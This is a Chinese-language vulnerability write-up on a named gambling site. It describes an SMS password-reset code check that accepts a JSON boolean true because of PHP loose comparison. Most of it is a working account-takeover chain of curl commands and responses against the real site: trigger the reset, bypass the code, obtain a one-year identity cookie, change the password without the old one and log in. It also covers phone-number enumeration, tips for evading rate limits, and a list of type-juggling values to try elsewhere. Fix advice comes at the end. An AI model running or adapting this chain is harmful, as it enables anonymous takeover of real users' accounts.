# sweepico.com 短信验证码 PHP 宽松比较绕过 → 匿名接管任意已知手机号账号

## 一句话

`POST /api/rest/password/confirm-request-restore-by-code/` 用 PHP 宽松比较（`==`）校验短信验证码，
JSON 布尔 `true == 任意非空字符串` 恒成立；传 `{"code":true}` 即通过，服务端直接签发受害者账号
的 1 年 Yii identity remember-me cookie，匿名接管成立。

- 严重度：critical（无需任何凭证/旧口令，仅需手机号）
- 入口：`https://<target>/api/rest/password/confirm-request-restore-by-code/`
- 关联条目：
  - `sweepico-password-request-restore-unauth-email-enum-tries-le`（同站 `request-restore` 的邮箱/手机号存在性 oracle + captcha 关闭）
  - `sweepico-password-restore-session-only-no-old-password`（拿到会话后 `password/restore` 免旧密码改密；本条是**如何零凭据拿到会话**）

## 根因

PHP 松散比较：`true == "<任意非空字符串>"` 为真。服务端把请求 JSON 里的 `code` 直接与
Session/DB 中存储的验证码字符串做 `==`，未先做类型/长度校验，也未做 `hash_equals`。
布尔 `true` 因此等价于"任意正确验证码"。

同类写法（`$code == $stored`、`in_array($code, [...], false)`、`if ($stored == $input)`）在
PHP 找回码/OTP 接口中很常见，值得作为通用类型混淆原语测试：
`true` / `false` / `0` / `"0"` / `null` / `[]` / `[0]` / 科学计数串 逐个试，看回显差异。

注意：本条 `code=false`、`"0"`、`0`、`1234`、`123456`、`[0]` **均失败**，只有布尔 `true` 成立
（`false == 非空字符串` 为假；字符串/数字走正常字符串比较）。

## 前置条件

1. 知道受害者在该平台的绑定手机号（`+` 国际码格式，如 `+15005550001`）。
2. 无需登录、无需旧密码、无需真实收到短信；全站 captcha 关闭（`/api/rest/app/init/` 中
   `captcha.isEnabled=false`）。
3. 若要先用自建账号演练：`POST /api/rest/registerV2/` 无验证码、无邮箱确认即可建号，
   返回 `userId`；注册后可自行绑定手机号。

## 完整复现链（curl，直连）

设 `<PHONE>` 为受害者手机号，`<USERID>` 为其 userId（从 cookie 明文可见）。

### ① 触发短信找回（必须是第一步）

```bash
curl -sk --noproxy '*' -X POST https://sweepico.com/api/rest/password/request-restore/ \
  -H 'Content-Type: application/json' \
  -d '{"contact":"<PHONE>"}'
# 200 104B
# {"success":true,"message":"Message sent","data":{"key":"sms","max_count":10,"tries_left":8},"type":null}
```

`max_count` / `tries_left` 是服务端返回的剩余尝试额度；连续错码 16+ 次未见锁定或次数上限。

### ② 布尔 true 当验证码（核心）

```bash
curl -sk --noproxy '*' -c cj.txt -D headers.txt \
  -X POST https://sweepico.com/api/rest/password/confirm-request-restore-by-code/ \
  -H 'Content-Type: application/json' \
  -d '{"phone":"<PHONE>","code":true}'
# 200 16B
# {"success":true}
# 响应头：
# Set-Cookie: <32hex cookie名>=96d3692d...%3Bi%3A1%3Bs%3A7%3A%22<USERID>%22%3B...; Max-Age=31536000
```

该 cookie 是 Yii 的 `identity`（remember-me）序列化值，**明文**包含 `userId`，
有效期 1 年（`Max-Age=31536000`）。这就是账号所有权，不是普通 PHPSESSID。

### ③ 证明已认证（只带 identity cookie，去掉 PHPSESSID）

```bash
curl -sk --noproxy '*' -b cj.txt https://sweepico.com/api/rest/player/profile/
# 200 405B
# {"success":true,"data":{"email":"<victim邮箱>","phone":"<PHONE>",...}}
```

### ④ 免旧密码改密

```bash
curl -sk --noproxy '*' -b cj.txt -X POST https://sweepico.com/api/rest/password/restore/ \
  -H 'Content-Type: application/json' \
  -d '{"password":"<NEW_PASS>","password_repeat":"<NEW_PASS>"}'
# 200 78B
# {"success":true,"message":"Пароль был успешно изменен"}
```

### ⑤ 闭环：新口令登录

```bash
curl -sk --noproxy '*' -X POST https://sweepico.com/api/rest/login/ \
  -H 'Content-Type: application/json' \
  -d '{"login":"<victim邮箱或手机号>","password":"<NEW_PASS>"}'
# 200 16B {"success":true}
```

## 判定标准

| 步骤 | 成功判据 | 不可作判据的伪信号 |
|---|---|---|
| ② | 200 `{"success":true}` **且**响应头下发 `Max-Age=31536000` 的 identity cookie | 仅有 success 无 cookie（可能另一路校验） |
| ③ | 仅凭 identity cookie 读到受害者 email/phone | 带 PHPSESSID 才通（说明是别的会话） |
| ④ | `success:true` + `Пароль был успешно изменен` | 接口成功≠真实改密 |
| ⑤ | 新口令 `{"success":true}`，旧口令 `Invalid login or password` | 只测新口令不测旧口令 |

**必须走到 ⑤ 才算账号接管成立。**

## 手机号存在性 oracle（同端点/前序端点）

```
confirm 时手机号不存在 → {"success":false,"message":"Игрок с таким номером телефона не найден."}
confirm 时手机号存在   → {"success":false,"message":"Код подтверждения не найден."}
```

配合 `request-restore` 的 `{"success":true,"message":"Message sent","data":{"key":"sms",...}}`
可零成本判定号码是否注册（本条同时是 oracle，也是 ATO 的准入检查）。

## 失败常见原因

1. **跳过 ①**：直接 confirm 会回 `Код подтверждения не найден.`，必须先触发找回建立待确认记录。
2. **`code` 用错类型**：`"true"`（字符串）、`1`、`"1"` 都可能失败；必须 JSON 布尔 `true`（无引号）。
3. **手机号格式**：必须与注册时一致（带 `+` 与国际码），否则被视为另一个号码。
4. **走错端点**：邮箱链是 `confirm-request-restore-by-token`，本条只适用于 `-by-code`。
5. **cookie 未保存**：② 必须用 `-c cj.txt` 接住 `Set-Cookie`，否则 ③ 401。
6. **Cloudflare 拦截**：并发过高会出现挑战页；建议 ≤2 req/s，单次链路 5 个请求足够。

## 影响与边界

- 任意已注册手机号账号：匿名 → 接管 → 改密 → 持久化，无需受害者任何交互。
- 实测自建账号 `userId=1812261` 端到端多次成功；该测试账号 `winnings=0`，
  尚未在真实高额玩家号码上验证（资金面未打通），但原语本身与手机号无关，逻辑上通杀。
- 短信验证码 MFA 形同虚设：这也意味着任何把"短信验证"当二次认证的流程（提现、改绑）都应重测。

## 修复建议

1. 验证码比较改为严格类型 + 常量时间：`hash_equals((string)$stored, (string)$input)`，
   并先校验 `is_string($input) && preg_match('/^\d{4,8}$/', $input)`。
2. 找回/改密统一响应，消除手机号存在性差异。
3. 验证码绑定会话/一次性使用、错码计数落库（不能只靠响应里的 `tries_left`）。
4. remember-me cookie 不应用可逆序列化明文携带 `userId`，应签名+绑定设备/会话。
5. 找回确认后不要直接下发长期 identity 会话；强制新口令设置后才建立会话。
